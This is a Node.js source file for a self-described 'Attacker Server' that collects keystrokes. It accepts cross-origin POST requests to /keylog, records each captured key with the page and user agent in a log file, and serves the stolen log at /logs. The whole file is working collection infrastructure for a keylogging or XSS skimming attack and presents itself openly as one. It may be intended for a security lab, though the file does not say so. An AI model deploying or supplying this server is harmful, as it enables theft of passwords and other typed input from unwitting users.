const http = require('http');
const fs = require('fs');
const path = require('path');
const url = require('url');

const PORT = 3002;
const LOGFILE = 'keylog.txt';

// Create the server
const server = http.createServer((req, res) => {
  // Set CORS headers to allow requests from any origin
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  // Handle preflight requests
  if (req.method === 'OPTIONS') {
    res.writeHead(200);
    res.end();
    return;
  }

  const parsedUrl = url.parse(req.url, true);
  const pathname = parsedUrl.pathname;

  console.log(`${new Date().toISOString()} - ${req.method} ${pathname}`);

  if (req.method === 'POST' && pathname === '/keylog') {
    let body = '';

    req.on('data', chunk => {
      body += chunk.toString();
    });

    req.on('end', () => {
      try {
        const data = JSON.parse(body);
        const timestamp = new Date().toISOString();
        const logEntry = `[${timestamp}] Key: "${data.key}" | Page: ${data.page || 'unknown'} | User Agent: ${req.headers['user-agent'] || 'unknown'}\n`;
        
        // Append to log file
        fs.appendFileSync(LOGFILE, logEntry);
        
        console.log(`Keystroke logged: ${data.key}`);
        
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ status: 'success', message: 'Keystroke logged' }));
      } catch (error) {
        console.error('Error parsing request:', error);
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ status: 'error', message: 'Invalid JSON' }));
      }
    });
  } else if (req.method === 'GET' && pathname === '/logs') {
    // Endpoint to view logs
    try {
      if (fs.existsSync(LOGFILE)) {
        const logs = fs.readFileSync(LOGFILE, 'utf8');
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end(logs);
      } else {
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end('No logs available yet.');
      }
    } catch (error) {
      console.error('Error reading logs:', error);
      res.writeHead(500, { 'Content-Type': 'text/plain' });
      res.end('Error reading logs');
    }
  } else if (req.method === 'GET' && pathname === '/') {
    // Simple status page
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`
      <html>
        <head><title>Attacker Server</title></head>
        <body>
          <h1>Attacker Server Running</h1>
          <p>Server is listening on port ${PORT}</p>
          <p>Endpoints:</p>
          <ul>
            <li>POST /keylog - Log keystrokes</li>
            <li>GET /logs - View captured logs</li>
          </ul>
          <a href="/logs">View Logs</a>
        </body>
      </html>
    `);
  } else {
    res.writeHead(404, { 'Content-Type': 'text/plain' });
    res.end('Not Found');
  }
});

// Start the server
server.listen(PORT, () => {
  console.log(`Attacker server running on http://localhost:${PORT}`);
  console.log(`Keystroke logs will be saved to: ${path.resolve(LOGFILE)}`);
  console.log('Press Ctrl+C to stop the server');
});

// Handle graceful shutdown
process.on('SIGINT', () => {
  console.log('\nShutting down attacker server...');
  server.close(() => {
    console.log('Server closed.');
    process.exit(0);
  });
}); 